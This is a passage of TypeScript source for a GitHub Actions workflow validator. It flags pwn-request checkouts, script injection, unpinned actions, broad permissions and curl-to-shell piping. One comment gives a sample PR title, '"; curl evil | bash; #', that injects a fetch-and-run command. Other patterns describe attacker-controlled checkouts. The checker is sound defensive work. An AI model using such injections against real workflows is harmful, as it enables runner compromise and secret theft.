  positions: Positions,
  add: Add,
): void {
  const { id: jobId, raw: rawJob, line: jobLine } = entry;

  if (!isRecord(rawJob)) {
    add({
      id: 'job-not-mapping',
      severity: 'error',
      title: `Job “${jobId}” is not a mapping.`,
      detail: 'Each job must be an object with at least `runs-on` (or `uses:` for a reusable workflow).',
      line: jobLine,
      remediation: 'Define the job as `<job-id>:` with `runs-on:` and `steps:` (or `uses:`).',
    });
    return;
  }

  const job = rawJob as WorkflowJob;
  const meant = meantKeys(rawJob, JOB_KEYS);

  // A job is valid if it either runs on a runner OR calls a reusable workflow.
  const hasRunsOn = job['runs-on'] !== undefined && job['runs-on'] !== null;
  const isReusable = typeof job.uses === 'string' && job.uses.trim() !== '';
  if (!hasRunsOn && !isReusable && !meant.has('runs-on') && !meant.has('uses')) {
    add({
      id: 'job-missing-runs-on',
      severity: 'error',
      title: `Job “${jobId}” has no \`runs-on\` or \`uses\`.`,
      detail:
        'A job must specify the runner it executes on (`runs-on:`) or reference a reusable workflow (`uses:`).',
      line: jobLine,
      remediation: 'Add `runs-on: ubuntu-latest` (or another runner), or `uses:` a reusable workflow.',
    });
  }

  // Every `needs:` entry must name a job that actually exists in this file —
  // GitHub rejects the whole workflow otherwise (and a rename is the usual cause).
  let needsLine: number | undefined;
  for (const dep of toStringList(job.needs)) {
    if (jobIds.has(dep)) continue;
    add({
      id: 'job-needs-unknown',
      severity: 'error',
      title: `Job “${jobId}” needs “${dep}”, which is not a job in this workflow.`,
      detail:
        'Every value under `needs:` must be the ID of another job in the same workflow file. A stale or misspelled ID makes the workflow invalid, so no job runs.',
      line: (needsLine ??= findJobChildLine(lines, jobLine, 'needs') ?? jobLine),
      remediation: `Point \`needs:\` at an existing job ID (one of: ${idList}), or remove the dependency.`,
    });
  }

  // The needs context only holds the jobs listed under `needs:`; any other
  // needs.<job> silently expands to an empty string (actionlint flags it too).
  const listed = new Set(toStringList(job.needs).map((d) => d.toLowerCase()));
  for (const dep of namesBelow(job, needsIn, needsRead)) {
    if (listed.has(dep.toLowerCase())) continue;
    add({
      id: 'needs-ref-not-listed',
      severity: 'warning',
      title: `Job “${jobId}” reads \`needs.${dep}\`, but “${dep}” is not listed in its \`needs:\`.`,
      detail:
        'The `needs` context only contains the jobs named under `needs:`. Any other `needs.<job>` reference expands to an empty string, and the job does not wait for that job to finish.',
      line: findLine(lines, { test: (l) => l.includes(`needs.${dep}`) }, jobLine) ?? jobLine,
      remediation: `Add \`${dep}\` to \`needs:\` for job “${jobId}”.`,
    });
  }

  // `secrets` is not an available context in a job-level `if:`.
  checkSecretsInIf(`Job “${jobId}”`, job.if, findJobChildLine(lines, jobLine, 'if') ?? jobLine, add);

  // `strategy:` is legal on BOTH runner jobs and reusable-workflow calls, so it
  // is checked before the reusable branch returns.
  checkStrategy(jobId, job, lines, jobLine, positions, add);

  // Reusable-workflow jobs have no steps, but they are NOT unvalidatable: the
  // ref still needs pinning and `secrets: inherit` under pull_request_target is
  // a live credential-exfiltration path. This used to be a bare early return.
  if (isReusable) {
    checkReusableJob(jobId, job, lines, jobLine, triggers, add);
    return;
  }

  if (job.steps === undefined || job.steps === null) {
    if (meant.has('steps')) return;
    add({
      id: 'job-missing-steps',
      severity: 'warning',
      title: `Job “${jobId}” has no \`steps\`.`,
      detail: 'A runner-based job with no steps does nothing. Did you forget to add steps?',
      line: jobLine,
      remediation: 'Add a `steps:` list, even if just a single `run:` or `uses:` step.',
    });
    return;
  }

  if (!Array.isArray(job.steps)) {
    add({
      id: 'steps-not-list',
      severity: 'error',
      title: `\`steps\` for job “${jobId}” must be a list.`,
      detail: 'Steps are a YAML sequence; each item is a step with `uses:` or `run:`.',
      line: jobLine,
      remediation: 'Make `steps:` a list of `- uses: …` / `- run: …` items.',
    });
    return;
  }

  // Each finding points at THAT step's own line (see StepEntry for the fallback).
  eachStep(entry, 0, add, ({ raw: rawStep, label }, stepLine, add) => {
    if (!isRecord(rawStep)) {
      add({
        id: 'step-not-mapping',
        severity: 'error',
        title: `Step ${label} in job “${jobId}” is not a mapping.`,
        detail: 'Each step must be an object containing either `uses:` or `run:`.',
        line: stepLine,
        remediation: 'Write each step as `- uses: …` or `- run: …`.',
      });
      return;
    }
    const step = rawStep as WorkflowStep;
    checkSecretsInIf(`Step ${label} in job “${jobId}”`, step.if, stepLine, add);
    const usesDeclared = Object.hasOwn(step, 'uses');
    const hasUses = typeof step.uses === 'string' && step.uses.trim() !== '';
    const hasRun = isCommand(step.run);

    if (hasUses && hasRun) {
      // GitHub rejects the workflow rather than guessing which one you meant.
      add({
        id: 'step-uses-and-run',
        severity: 'error',
        title: `Step ${label} in job “${jobId}” declares both \`uses\` and \`run\`.`,
        detail:
          'A step either invokes an action (`uses:`) or executes a shell command (`run:`) — never both. GitHub rejects a step that sets both keys.',
        line: stepLine,
        remediation:
          'Split it into two steps: one with `uses:` for the action and one with `run:` for the command.',
      });
    } else if (usesDeclared && !hasUses) {
      add({
        id: 'step-empty-uses',
        severity: 'error',
        title: `Step ${label} in job “${jobId}” has an empty \`uses\`.`,
        detail:
          'The step declares `uses:` but gives no action reference, so there is nothing to run.',
        line: stepLine,
        remediation:
          'Give `uses:` an action reference (`owner/repo@<sha>`, `./local-action`, or `docker://image`), or delete the key.',
      });
    } else if (!hasUses && !hasRun && !hasOtherAction(rawStep)) {
      add({
        id: 'step-missing-action',
        severity: 'error',
        title: `Step ${label} in job “${jobId}” has neither \`uses\` nor \`run\`.`,
        detail: 'A step must either run a shell command (`run:`) or invoke an action (`uses:`).',
        line: stepLine,
        remediation: 'Add a `run:` command or a `uses:` action reference to the step.',
      });
    }
  });
}

/**
 * Does `run:` hold a command? YAML reads an unquoted `true`, `false` or `42` as
 * a yes/no value or a number, and GitHub runs it as text all the same.
 */
function isCommand(run: unknown): boolean {
  if (typeof run === 'string') return run.trim() !== '';
  return typeof run === 'boolean' || typeof run === 'number';
}

/**
 * Does a step without `uses` and `run` still do something? The step forms
 * `parallel`, `wait` and `cancel` need a value; `wait-all` works without one. A
 * misspelled key (`rnu:`) counts too, because `unknown-key` reports it.
 */
function hasOtherAction(step: Record<string, unknown>): boolean {
  if (Object.hasOwn(step, 'wait-all')) return true;
  if (['parallel', 'wait', 'cancel'].some((k) => step[k] !== undefined && step[k] !== null)) return true;
  const meant = meantKeys(step, STEP_KEYS);
  return ['uses', 'run', 'parallel', 'wait', 'wait-all', 'cancel'].some((k) => meant.has(k));
}

/** The answers of `needsIn` by map or list. */
const needsRead = new WeakMap<object, Set<string>>();

/** The jobs a text reads from `needs`: an `if:` is an expression whole, any other text only inside `${{ }}`. */
const needsIn: ReadNames = (text, key) =>
  (key === 'if' ? [text] : [...text.matchAll(/\$\{\{([\s\S]*?)\}\}/g)].map((m) => m[1])).flatMap((body) =>
    [...body.matchAll(/(?<![\w.-])needs\.([A-Za-z_][\w-]*)/g)].map((m) => m[1]),
  );

/** `secrets` is not in the context-availability list for a job or step `if:`;
 *  the runner fails the workflow with "Unrecognized named-value: 'secrets'". */
function checkSecretsInIf(
  where: string,
  cond: unknown,
  line: number | undefined,
  add: Add,
): void {
  if (typeof cond !== 'string' || !/(?<![\w.-])secrets\s*[.[]/.test(cond)) return;
  add({
    id: 'secrets-in-if',
    severity: 'error',
    title: `${where} reads \`secrets\` in its \`if:\`, where that context is not available.`,
    detail:
      'GitHub does not expose the `secrets` context to `if:` conditions, so the run fails with "Unrecognized named-value: \'secrets\'".',
    line,
    remediation:
      "Map the secret into `env:` (e.g. `env: { TOKEN: ${{ secrets.TOKEN }} }`) and test `env.TOKEN != ''` in the `if:` instead.",
  });
}

/** Normalise a scalar-or-sequence YAML value (e.g. `needs:`) into a string list. */
function toStringList(v: unknown): string[] {
  return (Array.isArray(v) ? v : [v])
    .filter((x): x is string => typeof x === 'string' && x.trim() !== '')
    .map((x) => x.trim());
}

/* ────────────────────────────────────────────────────────────────────────── *
 *  Security checks — the differentiator.
 * ────────────────────────────────────────────────────────────────────────── */

function runSecurityChecks(
  wf: Workflow,
  lines: string[],
  jobs: JobEntry[],
  add: Add,
): void {
  const triggers = collectTriggers(wf.on);
  const usesPullRequestTarget = triggers.has('pull_request_target');

  if (usesPullRequestTarget) checkPwnRequest(jobs, lines, add);
  checkScriptInjection(lines, add);
  checkUnpinnedActions(jobs, lines, add);
  checkPermissions(wf, jobs, lines, add);
  checkPipeToShell(lines, add);
  if (usesPullRequestTarget || triggers.has('pull_request')) checkSecretsInPullRequest(lines, add);
}

/**
 * Collect the set of trigger event names from `on:`, which may be a string,
 * a list of strings, or a mapping of event → config.
 */
function collectTriggers(on: unknown): Set<string> {
  const names = isRecord(on) ? Object.keys(on) : Array.isArray(on) ? on : [on];
  return new Set(names.filter((n): n is string => typeof n === 'string'));
}

/* (a) ─ pull_request_target + checkout of PR head → arbitrary code execution ─
 *
 * `pull_request_target` runs with a READ/WRITE token AND access to secrets,
 * evaluated against the BASE repo — but if the workflow then checks out the PR
 * head (`ref: ${{ github.event.pull_request.head.sha }}` / `head.ref`, or
 * `ref: refs/pull/.../merge`), it executes attacker-controlled code with that
 * privileged token. This is the canonical "pwn request" supply-chain hole.
 */
/** A checkout `ref:` that resolves to attacker-controlled PR head code. */
const UNTRUSTED_CHECKOUT_REF_RE =
  /\$\{\{\s*github\.(?:event\.pull_request\.head\.(?:sha|ref|label)|event\.pull_request\.merge_commit_sha|head_ref)\s*\}\}/i;

function isUntrustedCheckoutRef(ref: string): boolean {
  return UNTRUSTED_CHECKOUT_REF_RE.test(ref) || /refs\/pull\//i.test(ref);
}

function checkPwnRequest(jobs: JobEntry[], lines: string[], add: Add): void {
  // IMPORTANT: this rule reads the PARSED tree only. A raw text scan cannot
  // tell a real `ref:` from the same words inside a `#` comment (or a docstring
  // in a `run:` block), and used to raise a false ERROR on safe workflows that
  // merely *document* the pattern they are avoiding.
  let hasCheckout = false;
  let flagged = false;

  for (const job of jobs) {
    eachStep(job, 1, add, ({ raw: rawStep }, line, add) => {
      if (!isRecord(rawStep)) return;
      const step = rawStep as WorkflowStep;
      // Only `actions/checkout` can place PR code on the runner's disk.
      if (!/^actions\/checkout@/i.test(asString(step.uses).trim())) return;
      hasCheckout = true;

      // Inspect ONLY this step's own `with.ref`; the default (no `ref:`) checks
      // out the BASE repo under pull_request_target, which is the safe case.
      const ref = isRecord(step.with) ? asString(step.with.ref).trim() : '';
      if (ref === '' || !isUntrustedCheckoutRef(ref)) return;

      flagged = true;
      add({
        id: 'pull-request-target-checkout',
        severity: 'error',
        title: 'pull_request_target checks out untrusted PR code.',
        detail:
          'This workflow triggers on `pull_request_target` (privileged token + secrets) and checks out the pull request head. Any fork contributor can run arbitrary code with your repository’s write token — the classic “pwn request” vulnerability.',
        line,
        remediation:
          'Do not check out PR head in `pull_request_target`. Use `pull_request` for untrusted code, or split into a privileged job (no checkout of PR code) and an unprivileged build job, and never expose secrets to checked-out PR code.',
      });
    });
  }

  if (!flagged && hasCheckout) {
    // Checkout present but we could not prove it targets the PR head — still
    // worth a warning, because the default checkout under pull_request_target
    // is the base ref (safer) but the combination is easy to make unsafe.
    add({
      id: 'pull-request-target-checkout-review',
      severity: 'warning',
      title: 'pull_request_target uses checkout — review carefully.',
      detail:
        'A `pull_request_target` workflow runs with a privileged token and secrets. Combining it with `actions/checkout` is risky: if any step builds, installs, or runs code from the PR, a fork can execute code with your write token.',
      line: findLine(lines, /pull_request_target/i),
      remediation:
        'Confirm you never execute PR-provided code (build scripts, dependencies, makefiles) in this workflow, or move untrusted work to a separate `pull_request` workflow.',
    });
  }
}

/* (b) ─ Script injection via untrusted ${{ github.event.* }} in `run:` ────────
 *
 * GitHub expands `${{ … }}` BEFORE the shell runs. If an attacker-controlled
 * value (PR title/body, branch name, comment, …) is interpolated directly into
 * a `run:` block, the attacker can break out of the intended command and run
 * their own — e.g. a PR title of `"; curl evil | bash; #` becomes shell code.
 * We scan each `run:` block's source lines for these untrusted contexts.
 */
function checkScriptInjection(lines: string[], add: Add): void {
  // Only scan lines that belong to a `run:` shell block. Interpolating an
  // untrusted context into a `with:`/`env:` INPUT (e.g. `ref: ${{ github.head_ref }}`)
  // is NOT shell injection, so scanning the whole document would false-positive.
  const RUN_RE = /^(\s*)(?:-\s*)?run:\s*(.*)$/;
  const seenLines = new Set<number>();

  const flag = (ln: number, text: string) => {
    if (seenLines.has(ln)) return;
    if (ANY_EXPRESSION_RE.test(text) && UNTRUSTED_CONTEXT_RE.test(text)) {
      seenLines.add(ln);
      add({
        id: 'script-injection',
        severity: 'warning',
        title: 'Untrusted input interpolated into a shell command.',
        detail:
          'An attacker-controlled GitHub context (such as a PR title, body, or branch name) is expanded directly inside a `run:` step. Because `${{ … }}` is substituted before the shell executes, a malicious value can inject and run arbitrary commands.',
        line: ln,
        remediation:
          'Pass the value through an environment variable instead of inline interpolation, e.g. set `env: { TITLE: ${{ github.event.pull_request.title }} }` and reference `"$TITLE"` in the script (quoted).',
      });
    }
  };

  for (let i = 0; i < lines.length; i++) {
    const m = lines[i].match(RUN_RE);
    if (!m) continue;
    const indent = m[1].length;
    const inline = m[2].trim();
    if (/^[|>]/.test(inline)) {
      // Block scalar (`run: |` / `run: >`): scan the more-indented body lines.
      for (let j = i + 1; j < lines.length; j++) {
        if (lines[j].trim() === '') continue;
        const lineIndent = lines[j].length - lines[j].replace(/^\s+/, '').length;
        if (lineIndent <= indent) break; // dedent → block ended
        flag(j + 1, lines[j]);
      }
    } else {
      // Inline `run:` command on the same line.
      flag(i + 1, lines[i]);
    }
  }
}

/* (c) ─ Unpinned third-party actions (`uses: owner/repo@vN` / `@branch`) ──────
 *
 * A tag or branch ref is MUTABLE: the owner (or an attacker who compromises the
 * action repo) can repoint `v4`/`main` at malicious code that then runs with
 * your workflow’s token. Pinning to a full commit SHA freezes the exact code.
 * First-party `actions/*` and `github/*` are lower risk (info, not warning) but
 * the same advice applies.
 */
function checkUnpinnedActions(
  jobs: JobEntry[],
  lines: string[],
  add: Add,
): void {
  // Walk the PARSED steps, not the raw lines. A text scan cannot tell a real
  // `uses:` from the same word inside a `run: |` heredoc or behind a `#` — the
  // hazard this engine documents for the `ref:` scan and then fell into here.
  // Comments do not survive parsing, and a heredoc is just a string value.
  for (const entry of jobs) {
    if (!isRecord(entry.raw)) continue;
    const job = entry.raw as WorkflowJob;
    // A job-level `uses:` is a reusable-workflow call — checkReusableJob owns
    // its ref pinning, so reporting it here too would double up.
    if (asString(job.uses).trim() !== '') continue;

    eachStep(entry, 2, add, ({ raw: step }, stepLine, add) => {
      if (!isRecord(step)) return;
      const ref = asString((step as WorkflowStep).uses).trim();
      if (ref === '') return;

      // Skip local actions (`./path`) and Docker refs (`docker://…`) — different
      // pinning rules; SHA pinning does not apply.
      if (ref.startsWith('./') || ref.startsWith('docker://')) return;

      const refMatch = ref.match(USES_REF_RE);
      if (!refMatch) return; // not an owner/repo@ref form

      const owner = refMatch[1];
      const after = refMatch[3].trim();
      // Some uses include a subpath: owner/repo/path@ref — `owner` is still index 1.
      if (FULL_SHA_RE.test(after)) return; // already pinned to a commit SHA ✓

      // Without a line for the step or its job, search the text.
      const line =
        stepLine ?? findLine(lines, { test: (l) => l.includes(ref) && /uses\s*:/.test(l) });

      const firstParty = /^(actions|github)$/i.test(owner);
      add({
        id: firstParty ? 'unpinned-first-party-action' : 'unpinned-action',
        severity: firstParty ? 'info' : 'warning',
        title: firstParty
          ? `First-party action “${ref}” is pinned to a tag, not a SHA.`
          : `Third-party action “${ref}” is not pinned to a commit SHA.`,
        detail: firstParty
          ? 'This action is maintained by GitHub, so the risk is lower, but tags and branches are still mutable. Pinning to a full commit SHA guarantees the exact code you reviewed runs every time.'
          : 'This action is referenced by a mutable tag or branch (e.g. `@v4` or `@main`). The maintainer — or anyone who compromises the action — can repoint it to malicious code that runs with your workflow’s token and secrets.',
        line,
        remediation: `Pin to a full 40-character commit SHA, e.g. \`uses: ${owner}/…@<sha>\`, and add a comment with the human-readable version. Tools like Dependabot can keep the SHA up to date.`,
      });
    });
  }
}

/* (d) ─ Over-broad or implicit permissions ───────────────────────────────────
 *
 * `permissions: write-all` (or `contents: write` everywhere) grants the job
 * token far more than it needs; a compromised step or action then has broad
 * write access. With NO top-level `permissions:`, the token defaults to the
 * repository/org setting — historically read/write — which is broader than the
 * least-privilege default of read-only. Recommend declaring least privilege.
 */
function checkPermissions({ permissions: topPerms }: Workflow, jobs: JobEntry[], lines: string[], add: Add): void {
  const topDeclared = topPerms !== undefined && topPerms !== null;
  const writeAllLine = findLine(lines, /permissions:\s*write-all/i);

  const isWriteAll = (p: unknown): boolean => asString(p).trim().toLowerCase() === 'write-all';
  const permissionsOf = (job: unknown): unknown => (isRecord(job) ? job.permissions : undefined);
  const someDeclare = jobs.some(({ raw }) => permissionsOf(raw) !== undefined);

  if (isWriteAll(topPerms)) {
    add({
      id: 'permissions-write-all',
      severity: 'warning',
      title: 'Top-level `permissions: write-all` is over-broad.',
      detail:
        '`write-all` grants the GITHUB_TOKEN write access to every scope (contents, packages, deployments, …). A single compromised step or action then inherits all of it.',
      line: writeAllLine,
      remediation:
        'Declare only the scopes you need, e.g. `permissions: { contents: read }`, and elevate per-job where a specific write is required.',
    });
  } else if (!topDeclared && !someDeclare) {
    // No top-level permissions and none on a job: the default token scope
    // applies, so recommend an explicit default.
    add({
      id: 'permissions-missing',
      severity: 'warning',
      title: 'No top-level `permissions:` — token defaults are broad.',
      detail:
        'Without an explicit `permissions:` block, the GITHUB_TOKEN inherits the repository/organization default, which can be read/write. Declaring least privilege limits the blast radius if a step is compromised.',
      line: 1,
      remediation:
        'Add a top-level `permissions: { contents: read }` (or `permissions: read-all`) and grant additional scopes only to the jobs that need them.',
    });
  }

  // Also flag any job that opts into write-all even when the top level is fine.
  for (const { id: jobId, raw } of jobs) {
    if (!isWriteAll(permissionsOf(raw))) continue;
    add({
      id: 'job-permissions-write-all',
      severity: 'warning',
      title: `Job “${jobId}” requests \`permissions: write-all\`.`,
      detail:
        'This job grants its token write access to every scope. Scope it down to only what the job needs.',
      line: writeAllLine,
      remediation: 'Replace `write-all` with the specific scopes the job requires.',
    });
  }

  // Enumerated scopes: names, values, and "write-all with extra steps".
  checkPermissionsMap(topPerms, 'the workflow', lines, 1, add);
  for (const { id: jobId, raw } of jobs) {
    checkPermissionsMap(permissionsOf(raw), `job “${jobId}”`, lines, findKey(lines, jobId), add);
  }

  // Partial coverage. The block above only nudges when NO job declares
  // permissions, so a single `permissions: {}` job used to buy silence for
  // every other job in the file. Name the jobs that are actually uncovered.
  if (topDeclared || !someDeclare) return;
  const answers = new WeakMap<object, boolean>();
  for (const { id: jobId, raw: job, steps } of jobs) {
    // Only nudge jobs that actually use the token — a pure-echo job
    // inherits a scope it never reads, and nagging about it is noise.
    if (!isRecord(job) || job.permissions !== undefined || !usesToken(job, steps, answers)) continue;
    add({
      id: 'job-missing-permissions',
      severity: 'info',
      title: `Job “${jobId}” has no \`permissions:\` while other jobs in this file do.`,
      detail:
        'With no top-level `permissions:` block, this job falls back to the repository default — which is often broader than the jobs that DID declare their own. Mixed coverage like this is usually an oversight rather than a decision.',
      line: findKey(lines, jobId),
      remediation:
        'Give this job its own `permissions:` block, or add a top-level `permissions: { contents: read }` so every job starts from least privilege.',
    });
  }
}

/** Every scope name GitHub accepts under `permissions:` (verified 2026-08). */
const PERMISSION_SCOPES = [
  'actions',
  'attestations',
  'checks',
  'contents',
  'deployments',
  'discussions',
  'id-token',
  'issues',
  'models',
  'packages',
  'pages',
  'pull-requests',
  'repository-projects',
  'security-events',
  'statuses',
] as const;

/**
 * Scopes GitHub added later (2026-12). Accepted, but neither counted as a write
 * nor suggested: in the list above they would change the text of true findings.
 */
const NEWER_PERMISSION_SCOPES = [
  'artifact-metadata',
  'code-quality',
  'copilot-requests',
  'drives',
  'vulnerability-alerts',
];

const PERMISSION_VALUES = new Set(['read', 'write', 'none']);

/** Enumerated write scopes at or above this count read as write-all. */
const BROAD_WRITE_THRESHOLD = 3;

/** Nearest valid scope to a typo, by prefix overlap then length similarity. */
function nearestScope(name: string): string | undefined {
  const lower = name.toLowerCase();
  let best: string | undefined;
  let bestScore = 0;
  for (const scope of PERMISSION_SCOPES) {
    let common = 0;
    while (common < lower.length && common < scope.length && lower[common] === scope[common]) {
      common += 1;
    }
    // Require a real prefix overlap so unrelated names get no suggestion.
    const score = common - Math.abs(scope.length - lower.length) * 0.1;
    if (common >= 3 && score > bestScore) {
      bestScore = score;
      best = scope;
    }
  }
  return best;
}

/**
 * Validate one `permissions:` mapping — scope names, scope values, and the
 * enumerated-write-everything case. `isWriteAll` only ever matched the literal
 * string `write-all`, so the shape people actually ship (four or five scopes
 * each set to `write`) was invisible.
 */
function checkPermissionsMap(
  perms: unknown,
  where: string,
  lines: string[],
  line: number | undefined,
  add: Add,
): void {
  if (!isRecord(perms)) return;

  let writeCount = 0;
  for (const [scope, value] of Object.entries(perms)) {
    const newer = NEWER_PERMISSION_SCOPES.includes(scope);
    const wrong = (title: string, detail: string, remediation: string) =>
      add({
        id: 'permissions-unknown-scope',
        severity: 'error',
        title,
        detail,
        line: findKey(lines, scope, line),
        remediation,
      });
    if (!newer && !(PERMISSION_SCOPES as readonly string[]).includes(scope)) {
      const suggestion = nearestScope(scope);
      wrong(
        `“${scope}” is not a GitHub Actions permission scope.`,
        `GitHub rejects a workflow with an unrecognised key under \`permissions:\`, so ${where} will not run at all.`,
        suggestion
          ? `Did you mean \`${suggestion}\`?`
          : `Valid scopes are: ${PERMISSION_SCOPES.join(', ')}.`,
      );
      continue;
    }
    if (typeof value !== 'string' || !PERMISSION_VALUES.has(value.trim().toLowerCase())) {
      wrong(
        `\`${scope}: ${String(value)}\` is not a valid permission level.`,
        'Each scope must be `read`, `write`, or `none`.',
        `Set \`${scope}:\` to read, write, or none.`,
      );
      continue;
    }
    if (!newer && value.trim().toLowerCase() === 'write') writeCount += 1;
  }

  if (writeCount >= BROAD_WRITE_THRESHOLD) {
    add({
      id: 'permissions-broad-write',
      severity: 'warning',
      title: `${writeCount} write scopes granted to ${where} — that is write-all with extra steps.`,
      detail:
        'Granting most scopes write access gives a compromised step or action nearly the same reach as `write-all`, while looking deliberate.',
      line,
      remediation:
        'Keep only what the job provably uses. The common legitimate pairs are `contents: write` for a release and `id-token: write` for OIDC — very few jobs need more than two.',
    });
  }
}

/**
 * Does this job plausibly use the GITHUB_TOKEN? Drives the coverage nudge.
 * `answers` keeps what is known about each map and list, for all jobs.
 */
function usesToken(job: object, steps: StepList, answers: WeakMap<object, boolean>): boolean {
  const named = (v: unknown): boolean => {
    if (typeof v === 'string') return /secrets\.GITHUB_TOKEN|github\.token/i.test(v);
    if (typeof v !== 'object' || v === null) return false;
    return kept(answers, v, () => Object.entries(v).some(([k, x]) => named(k) || named(x)));
  };
  const usesAction = ({ raw }: StepEntry) => isRecord(raw) && asString((raw as WorkflowStep).uses).trim() !== '';
  return kept(answers, steps, () => steps.all.some(usesAction)) || named(job);
}

/* (e) ─ `curl … | bash` / `wget … | sh` in run steps ─────────────────────────
 *
 * Piping a network download straight into a shell runs whatever the server
 * returns — there is no review, no checksum, and a compromised or MITM’d host
 * executes arbitrary code in your runner with its token and secrets.
 */
function checkPipeToShell(lines: string[], add: Add): void {
  for (let i = 0; i < lines.length; i++) {
    if (PIPE_TO_SHELL_RE.test(lines[i])) {
      add({
        id: 'pipe-to-shell',
        severity: 'warning',
        title: 'Piping a network download directly into a shell.',
        detail:
          'A `curl … | bash` / `wget … | sh` pattern executes whatever the remote server returns, with no integrity check. A compromised host, hijacked domain, or MITM lets an attacker run arbitrary code on the runner.',
        line: i + 1,
        remediation:
          'Download to a file, verify a checksum/signature, then execute — or install via a pinned, trusted action or package manager instead.',
      });
    }
  }
}

/* (f) ─ secrets.* used in pull_request-triggered workflows (INFO) ─────────────
 *
 * `pull_request` from a fork does NOT expose repository secrets by default
 * (a safety measure), so referencing `secrets.*` in such a workflow either does
 * nothing useful for forks or — if it’s actually `pull_request_target` — runs
 * with secrets against untrusted code. Flag as info so the author confirms intent.
 */
function checkSecretsInPullRequest(lines: string[], add: Add): void {
  const line = findLine(lines, /\$\{\{\s*secrets\./i);
  if (line !== undefined) {
    add({
      id: 'secrets-in-pull-request',
      severity: 'info',
      title: 'Secrets referenced in a pull_request-triggered workflow.',
      detail:
        'Workflows triggered by `pull_request` from a fork do not receive repository secrets by default. If this runs as `pull_request_target`, the secrets ARE available to untrusted PR code — make sure that is intended.',
      line,
      remediation:
        'Confirm whether forks need these secrets. Prefer running secret-dependent steps on a trusted event (push, workflow_run) rather than untrusted PRs.',
    });
  }
}

/* ────────────────────────────────────────────────────────────────────────── *
 *  Finalize — sort by severity, de-duplicate, and roll up counts.
 * ────────────────────────────────────────────────────────────────────────── */

const SEVERITY_ORDER: Record<Severity, number> = { error: 0, warning: 1, info: 2 };

function finalize(findings: Finding[]): ValidateResult {
  // De-duplicate identical findings that two passes might both emit. The TITLE
  // is part of the key: distinct problems can legitimately share a rule id and
  // a line (or an unresolved line), and collapsing them hid real findings.
  const seen = new Set<string>();
  const deduped: Finding[] = [];
  for (const f of findings) {
    const key = `${f.id}@${f.line ?? '-'}@${f.title}`;
    if (seen.has(key)) continue;
    seen.add(key);
    deduped.push(f);
  }

  // Stable sort: severity first, then by line number (undefined lines last).
  deduped.sort((a, b) => {
    const s = SEVERITY_ORDER[a.severity] - SEVERITY_ORDER[b.severity];
    if (s !== 0) return s;
    const al = a.line ?? Number.MAX_SAFE_INTEGER;
    const bl = b.line ?? Number.MAX_SAFE_INTEGER;
    return al - bl;
  });

  const count = (severity: Severity) => deduped.filter((f) => f.severity === severity).length;
  const summary = { errors: count('error'), warnings: count('warning'), infos: count('info') };

  return { ok: true, findings: deduped, summary };
}
